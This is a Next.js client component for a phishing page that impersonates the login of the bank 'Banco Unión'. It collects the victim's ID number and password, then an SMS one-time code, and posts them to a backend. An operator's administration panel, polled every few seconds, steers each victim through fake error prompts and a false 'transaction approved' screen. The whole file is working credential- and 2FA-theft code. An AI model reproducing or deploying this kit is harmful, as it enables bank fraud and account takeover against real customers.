"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/union.css";
import type { UnionFlowState } from "@/app/api/test/b2e4f08a/route";

function UnionClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"LOGIN" | "WAITING" | "OTP" | "FINISH">("LOGIN");
  const [tipoDocumento, setTipoDocumento] = useState("Cédula de Ciudadanía");
  const [documento, setDocumento] = useState("");
  const [clave, setClave] = useState("");
  const [token, setToken] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINISH") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/b2e4f08a?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: UnionFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN");
          setClave("");
          setErrorMsg("Usuario o clave incorrectos. Por favor verifique e intente nuevamente.");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setToken("");
          setErrorMsg("El código dinámico o token ingresado es incorrecto o ha expirado.");
        } else if (flowState === "FINISH") {
          setStep("FINISH");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Unión:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Manejo de Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (documento.trim().length < 5) {
      setErrorMsg("El número de documento debe tener al menos 5 dígitos.");
      return;
    }

    if (clave.trim().length < 4) {
      setErrorMsg("La contraseña debe tener al menos 4 caracteres.");
      return;
    }

    setIsSubmitting(true);
    setStep("WAITING");

    try {
      const res = await fetch("/api/test/b2e4f08a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDocumento,
          documento: documento.trim(),
          clave: clave.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Ocurrió un error al procesar el ingreso.");
        setStep("LOGIN");
      }
    } catch {
      setErrorMsg("Error de conexión con el servidor. Intente nuevamente.");
      setStep("LOGIN");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo de OTP / Código Dinámico
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (token.trim().length !== 6) {
      setErrorMsg("El código de validación debe tener exactamente 6 dígitos numéricos.");
      return;
    }

    setIsSubmitting(true);
    setStep("WAITING");

    try {
      const res = await fetch("/api/test/b2e4f08a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          token: token.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Ocurrió un error al enviar el token.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de conexión con el servidor. Intente nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="union-page-wrapper">
      {/* Banner Superior Amarillo */}
      <header className="union-banner">
        <Image
          src="/test/b2e4f08a/img/l21.svg"
          alt="Banco Unión"
          width={220}
          height={52}
          className="union-banner-logo"
          priority
        />
      </header>

      {/* Contenido Principal */}
      <main className="union-main-container">
        {step === "LOGIN" && <h1 className="union-page-title">Inicia sesión</h1>}
        {step === "OTP" && <h1 className="union-page-title">Confirmacion</h1>}
        {step === "FINISH" && <h1 className="union-page-title">Transacción Exitosa</h1>}

        {errorMsg && (
          <div className="union-alert-error" role="alert" style={{ maxWidth: "600px", width: "100%" }}>
            {errorMsg}
          </div>
        )}

        {/* 1. Paso Login */}
        {step === "LOGIN" && (
          <div className="union-card-container">
            <div className="union-form-section">
              <form onSubmit={handleLoginSubmit}>
                <div className="union-form-group">
                  <label htmlFor="tipoDoc" className="union-label">
                    Tipo de documento
                  </label>
                  <div className="union-input-wrapper">
                    <select
                      id="tipoDoc"
                      className="union-select"
                      value={tipoDocumento}
                      onChange={(e) => setTipoDocumento(e.target.value)}
                    >
                      <option value="Cédula de Ciudadanía">Cédula de Ciudadanía</option>
                      <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                      <option value="Tarjeta de identidad">Tarjeta de identidad</option>
                      <option value="Pasaporte">Pasaporte</option>
                      <option value="Permiso por proteccion temporal">
                        Permiso por protección temporal
                      </option>
                    </select>
                    <Image
                      src="/test/b2e4f08a/img/chulo.png"
                      alt="Validado"
                      width={20}
                      height={20}
                      className="union-check-icon"
                    />
                  </div>
                </div>

                <div className="union-form-group">
                  <label htmlFor="numDoc" className="union-label">
                    Número de documento
                  </label>
                  <div className="union-input-wrapper">
                    <input
                      id="numDoc"
                      type="text"
                      inputMode="numeric"
                      className="union-input"
                      placeholder="Escribe tu número de documento"
                      maxLength={15}
                      value={documento}
                      onChange={(e) => {
                        const val = e.target.value.replace(/\D/g, "").slice(0, 15);
                        setDocumento(val);
                      }}
                      autoComplete="off"
                      autoFocus
                    />
                    <div className="union-input-icon">
                      <svg width="20" height="20" viewBox="0 0 32 32" fill="#666" xmlns="http://www.w3.org/2000/svg">
                        <circle cx="16" cy="12" r="6" />
                        <path d="M16 20c-6 0-10 3-10 5v3h20v-3c0-2-4-5-10-5z" />
                      </svg>
                    </div>
                  </div>
                </div>

                <div className="union-form-group">
                  <label htmlFor="password" className="union-label">
                    Contraseña
                  </label>
                  <div className="union-input-wrapper">
                    <input
                      id="password"
                      type="password"
                      className="union-input"
                      placeholder="Escribe tu contraseña"
                      maxLength={20}
                      value={clave}
                      onChange={(e) => setClave(e.target.value)}
                      autoComplete="off"
                    />
                    <div className="union-input-icon">
                      <svg width="20" height="20" fill="#666" viewBox="0 0 16 16">
                        <path d="M16 8s-3-5.5-8-5.5S0 8 0 8s3 5.5 8 5.5S16 8 16 8zm-8 4a4 4 0 1 1 0-8 4 4 0 0 1 0 8zm0-1.5a2.5 2.5 0 1 0 0-5 2.5 2.5 0 0 0 0 5z"/>
                      </svg>
                    </div>
                  </div>
                </div>

                <button
                  type="submit"
                  className="union-btn-primary"
                  disabled={!documento.trim() || !clave.trim() || isSubmitting}
                >
                  {isSubmitting ? "Ingresando..." : "Ingresa"}
                </button>

                <a href="#" className="union-link-forgot" onClick={(e) => e.preventDefault()}>
                  ¿Olvidaste tu contraseña?
                </a>
              </form>
            </div>

            <div className="union-image-section">
              <div className="union-circle-image-wrapper">
                <Image
                  src="/test/b2e4f08a/img/lacy.png"
                  alt="Banco Unión"
                  width={220}
                  height={220}
                  className="union-circle-img"
                  priority
                />
              </div>
              <div className="union-description">
                Ahora puedes realizar pagos, consignaciones<br />
                y transferencias de manera <b>segura, ágil y<br />cómoda</b>.
              </div>
            </div>
          </div>
        )}

        {/* 2. Paso Token / OTP */}
        {step === "OTP" && (
          <div className="union-otp-container">
            <p className="union-otp-desc">
              Para confirmar tu transacción, ingresa el código dinámico enviado por SMS a tu dispositivo móvil
            </p>

            <form onSubmit={handleOtpSubmit}>
              <div className="union-form-group">
                <label htmlFor="tokenInput" className="union-label">
                  Código de validación
                </label>
                <input
                  id="tokenInput"
                  type="text"
                  inputMode="numeric"
                  className="union-input union-otp-input"
                  placeholder="000000"
                  maxLength={6}
                  value={token}
                  onChange={(e) => {
                    const val = e.target.value.replace(/\D/g, "").slice(0, 6);
                    setToken(val);
                  }}
                  autoComplete="off"
                  autoFocus
                />
              </div>

              <button
                type="submit"
                className="union-btn-primary"
                disabled={token.length !== 6 || isSubmitting}
              >
                {isSubmitting ? "Verificando..." : "Confirmar"}
              </button>
            </form>
          </div>
        )}

        {/* 3. Paso Éxito */}
        {step === "FINISH" && (
          <div className="union-success-container">
            <div className="union-success-icon">✓</div>
            <h2 style={{ color: "#00a0e3", marginBottom: "12px", fontSize: "24px" }}>
              Autenticación Exitosa
            </h2>
            <p style={{ color: "#666", fontSize: "15px", lineHeight: "1.5" }}>
              Su transacción ha sido confirmada y aprobada satisfactoriamente en Banco Unión.
            </p>
          </div>
        )}
      </main>

      {/* Loader Overlay de Verificación */}
      {step === "WAITING" && (
        <div className="union-loader-overlay">
          <div className="union-loader-box">
            <div className="union-loader-avatar">
              <Image
                src="/test/b2e4f08a/img/210.jpg"
                alt="Verificando"
                width={70}
                height={70}
                style={{ borderRadius: "50%", objectFit: "cover" }}
              />
            </div>
            <div className="union-loader-text">Verificando información...</div>
          </div>
        </div>
      )}
    </div>
  );
}

export default function UnionPage() {
  return (
    <Suspense
      fallback={
        <div className="union-loader-overlay" style={{ background: "#ffffff" }}>
          <div className="union-loader-box" style={{ color: "#333" }}>
            <div className="union-loader-text">Cargando Banco Unión...</div>
          </div>
        </div>
      }
    >
      <UnionClientContent />
    </Suspense>
  );
}
